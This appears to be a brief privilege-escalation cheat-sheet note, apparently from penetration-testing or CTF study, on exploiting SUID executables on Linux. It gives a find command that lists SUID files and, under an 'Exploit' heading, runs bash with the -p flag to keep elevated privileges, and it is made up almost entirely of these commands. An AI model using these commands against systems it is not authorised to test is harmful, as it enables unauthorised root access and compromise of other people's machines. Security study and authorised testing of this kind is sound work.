# Exploiting SUID Executables(bash, binary)
## Search for SUID files 
`find / -perm /4000 2>/dev/null`
### Exploit
`ls -l /bin/bash` `/bin/bash -p`